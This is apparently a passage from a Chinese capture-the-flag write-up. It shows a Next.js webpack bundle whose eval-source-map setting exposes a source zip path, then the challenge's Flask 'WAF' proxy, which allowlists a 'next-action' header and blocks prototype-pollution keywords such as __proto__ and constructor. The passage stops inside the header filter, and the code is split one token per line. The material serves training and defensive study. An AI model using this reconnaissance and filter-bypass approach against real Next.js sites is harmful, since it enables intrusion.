STkFMU19ET19OT1RfVVNFX09SX1dBUk5fVVNFUlNfVEhFWV9DQU5OT1RfVVBHUkFERSxcbiAgICAgIGhhc093blByb3BlcnR5ID0gT2JqZWN0LnByb3RvdHlwZS5oYXNPd25Qcm9wZXJ0eSxcbiAgICAgIGlzQXJyYXlJbXBsID0gQXJyYXkuaXNBcnJheSxcbiAgICAgIGNyZWF0ZVRhc2sgPSBjb25zb2xlLmNyZWF0ZVRhc2tcbiAgICAgICAgPyBjb25zb2xlLmNyZWF0ZVRhc2tcbiAgICAgICAgOiBmdW5jdGlvbiAoKSB7XG4gICAgICAgICAgICByZXR1cm4gbnVsbDtcbiAgICAgICAgICB9O1xuICAgIFJlYWN0ID0ge1xuICAgICAgcmVhY3Rfc3RhY2tfYm90dG9tX2ZyYW1lOiBmdW5jdGlvbiAoY2FsbFN0YWNrRm9yRXJyb3IpIHtcbiAgICAgICAgcmV0dXJuIGNhbGxTdGFja0ZvckVycm9yKCk7XG4gICAgICB9XG4gICAgfTtcbiAgICB2YXIgc3BlY2lhbFByb3BLZXlXYXJuaW5nU2hvd247XG4gICAgdmFyIGRpZFdhcm5BYm91dEVsZW1lbnRSZWYgPSB7fTtcbiAgICB2YXIgdW5rbm93bk93bmVyRGVidWdTdGFjayA9IFJlYWN0LnJlYWN0X3N0YWNrX2JvdHRvbV9mcmFtZS5iaW5kKFxuICAgICAgUmVhY3QsXG4gICAgICBVbmtub3duT3duZXJcbiAgICApKCk7XG4gICAgdmFyIHVua25vd25Pd25lckRlYnVnVGFzayA9IGNyZWF0ZVRhc2soZ2V0VGFza05hbWUoVW5rbm93bk93bmVyKSk7XG4gICAgdmFyIGRpZFdhcm5BYm91dEtleVNwcmVhZCA9IHt9O1xuICAgIGV4cG9ydHMuRnJhZ21lbnQgPSBSRUFDVF9GUkFHTUVOVF9UWVBFO1xuICAgIGV4cG9ydHMuanN4REVWID0gZnVuY3Rpb24gKHR5cGUsIGNvbmZpZywgbWF5YmVLZXksIGlzU3RhdGljQ2hpbGRyZW4pIHtcbiAgICAgIHZhciB0cmFja0FjdHVhbE93bmVyID1cbiAgICAgICAgMWU0ID4gUmVhY3RTaGFyZWRJbnRlcm5hbHMucmVjZW50bHlDcmVhdGVkT3duZXJTdGFja3MrKztcbiAgICAgIGlmICh0cmFja0FjdHVhbE93bmVyKSB7XG4gICAgICAgIHZhciBwcmV2aW91c1N0YWNrVHJhY2VMaW1pdCA9IEVycm9yLnN0YWNrVHJhY2VMaW1pdDtcbiAgICAgICAgRXJyb3Iuc3RhY2tUcmFjZUxpbWl0ID0gMTA7XG4gICAgICAgIHZhciBkZWJ1Z1N0YWNrREVWID0gRXJyb3IoXCJyZWFjdC1zdGFjay10b3AtZnJhbWVcIik7XG4gICAgICAgIEVycm9yLnN0YWNrVHJhY2VMaW1pdCA9IHByZXZpb3VzU3RhY2tUcmFjZUxpbWl0O1xuICAgICAgfSBlbHNlIGRlYnVnU3RhY2tERVYgPSB1bmtub3duT3duZXJEZWJ1Z1N0YWNrO1xuICAgICAgcmV0dXJuIGpzeERFVkltcGwoXG4gICAgICAgIHR5cGUsXG4gICAgICAgIGNvbmZpZyxcbiAgICAgICAgbWF5YmVLZXksXG4gICAgICAgIGlzU3RhdGljQ2hpbGRyZW4sXG4gICAgICAgIGRlYnVnU3RhY2tERVYsXG4gICAgICAgIHRyYWNrQWN0dWFsT3duZXIgPyBjcmVhdGVUYXNrKGdldFRhc2tOYW1lKHR5cGUpKSA6IHVua25vd25Pd25lckRlYnVnVGFza1xuICAgICAgKTtcbiAgICB9O1xuICB9KSgpO1xuIl0sIm5hbWVzIjpbXSwiaWdub3JlTGlzdCI6WzBdLCJzb3VyY2VSb290IjoiIn0=\n//# sourceURL=webpack-internal:///(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/cjs/react-jsx-dev-runtime.development.js\n"
));

/***/
 
}),

/***/
 
"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/jsx-dev-runtime.js"
:

/*!****************************************************************************************************************************************************************!*\

 !*** ./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/jsx-dev-runtime.js ***!

 \****************************************************************************************************************************************************************/

/***/
 
((
module
,
 
__unused_webpack_exports
,
 
__webpack_require__
)
 
=>
 
{

"use strict"
;

eval
(
__webpack_require__
.
ts
(
"\n\nif (false) {} else {\n module.exports = __webpack_require__(/*! ./cjs/react-jsx-dev-runtime.development.js */ \"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/cjs/react-jsx-dev-runtime.development.js\");\n}\n//# sourceURL=[module]\n//# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJmaWxlIjoiKGFwcC1wYWdlcy1icm93c2VyKS8uL25vZGVfbW9kdWxlcy8ucG5wbS9uZXh0QDE2LjAuNl9AYmFiZWwrY29yZUA3LjI4LjVfcmVhY3QtZG9tQDE5LjIuMF9yZWFjdEAxOS4yLjBfX3JlYWN0QDE5LjIuMC9ub2RlX21vZHVsZXMvbmV4dC9kaXN0L2NvbXBpbGVkL3JlYWN0L2pzeC1kZXYtcnVudGltZS5qcyIsIm1hcHBpbmdzIjoiQUFBYTs7QUFFYixJQUFJLEtBQXFDLEVBQUUsRUFFMUMsQ0FBQztBQUNGLEVBQUUsNFJBQXNFO0FBQ3hFIiwic291cmNlcyI6WyIvYXBwL25vZGVfbW9kdWxlcy8ucG5wbS9uZXh0QDE2LjAuNl9AYmFiZWwrY29yZUA3LjI4LjVfcmVhY3QtZG9tQDE5LjIuMF9yZWFjdEAxOS4yLjBfX3JlYWN0QDE5LjIuMC9ub2RlX21vZHVsZXMvbmV4dC9kaXN0L2NvbXBpbGVkL3JlYWN0L2pzeC1kZXYtcnVudGltZS5qcyJdLCJzb3VyY2VzQ29udGVudCI6WyIndXNlIHN0cmljdCc7XG5cbmlmIChwcm9jZXNzLmVudi5OT0RFX0VOViA9PT0gJ3Byb2R1Y3Rpb24nKSB7XG4gIG1vZHVsZS5leHBvcnRzID0gcmVxdWlyZSgnLi9janMvcmVhY3QtanN4LWRldi1ydW50aW1lLnByb2R1Y3Rpb24uanMnKTtcbn0gZWxzZSB7XG4gIG1vZHVsZS5leHBvcnRzID0gcmVxdWlyZSgnLi9janMvcmVhY3QtanN4LWRldi1ydW50aW1lLmRldmVsb3BtZW50LmpzJyk7XG59XG4iXSwibmFtZXMiOltdLCJpZ25vcmVMaXN0IjpbMF0sInNvdXJjZVJvb3QiOiIifQ==\n//# sourceURL=webpack-internal:///(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/jsx-dev-runtime.js\n"
));

/***/
 
})

},

/******/
 
__webpack_require__
 
=>
 
{
 
// webpackRuntimeModules

/******/
 
var
 
__webpack_exec__
 
=
 
(
moduleId
)
 
=>
 
(
__webpack_require__
(
__webpack_require__
.
s
 
=
 
moduleId
))

/******/
 
__webpack_require__
.
O
(
0
,
 
[
"main-app"
],
 
()
 
=>
 
(
__webpack_exec__
(
"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/build/webpack/loaders/next-flight-client-entry-loader.js?modules=%7B%22request%22%3A%22%2Fapp%2Fapp%2Fpage.tsx%22%2C%22ids%22%3A%5B%5D%7D&server=false!"
)));

/******/
 
var
 
__webpack_exports__
 
=
 
__webpack_require__
.
O
();

/******/
 
_N_E
 
=
 
__webpack_exports__
;

/******/
 
}

]);
```

ATTENTION: An "eval-source-map" devtool has been used. 因为出题人配置了 Webpack 的 eval-source-map 模式，所以下载没成功，现在分析得到 zip 位置， // read /source-3527c84d-2ecc-4c76-9d83-7e83138c19a8.zip

```
#!/usr/bin/env python3

"""

Next-WAF 下一代应用防火墙

"""

from
 
flask
 
import
 
Flask
,
 
request
,
 
Response

import
 
requests

import
 
json

app
 
=
 
Flask
(
__name__
)

BACKEND_URL
 
=
 
"http://127.0.0.1:3000"

# 允许的 headers（小写）

ALLOWED_HEADERS
 
=
 
{

 
"host"
,

 
"user-agent"
,

 
"accept"
,

 
"accept-language"
,

 
"accept-encoding"
,

 
"cookie"
,

 
"connection"
,

 
"cache-control"
,

 
"pragma"
,

 
"next-action"
,

}

# 禁止的关键字（小写）

FORBIDDEN_KEYWORDS
 
=
 
[
"__proto__"
,
 
"constructor"
,
 
"prototype"
,
 
"
\\
u"
]

def
 
check_forbidden
(
value
):

 
"""

 递归检查值是否包含禁止的关键字

 对所有 string 类型进行检查，不区分大小写

 如果字符串是合法的 JSON，则解析并递归检查

 """

 
if
 
isinstance
(
value
,
 
str
):

 
lower_value
 
=
 
value
.
lower
()

 
for
 
keyword
 
in
 
FORBIDDEN_KEYWORDS
:

 
if
 
keyword
 
in
 
lower_value
:

 
return
 
False

 
# 尝试解析为 JSON，如果成功则递归检查

 
try
:

 
parsed
 
=
 
json
.
loads
(
value
.
strip
())

 
# 只有当解析结果是 dict 或 list 时才递归检查

 
if
 
isinstance
(
parsed
,
 
(
dict
,
 
list
,
 
str
)):

 
if
 
not
 
check_forbidden
(
parsed
):

 
return
 
False

 
except
 
(
json
.
JSONDecodeError
,
 
TypeError
):

 
# 不是有效的 JSON，已经通过了字符串检查，放行

 
pass

 
return
 
True

 
elif
 
isinstance
(
value
,
 
dict
):

 
for
 
k
,
 
v
 
in
 
value
.
items
():

 
# 检查 key（如果是字符串）

 
if
 
isinstance
(
k
,
 
str
):

 
lower_k
 
=
 
k
.
lower
()

 
for
 
keyword
 
in
 
FORBIDDEN_KEYWORDS
:

 
if
 
keyword
 
in
 
lower_k
:

 
return
 
False

 
# 递归检查 value

 
if
 
not
 
check_forbidden
(
v
):

 
return
 
False

 
return
 
True

 
elif
 
isinstance
(
value
,
 
list
):

 
for
 
item
 
in
 
value
:

 
if
 
not
 
check_forbidden
(
item
):

 
return
 
False

 
return
 
True

 
else
:

 
# 其他类型（int, float, bool, None）直接放行

 
return
 
True

def
 
filter_headers
(
headers
):

 
"""过滤 headers，只保留允许的
```
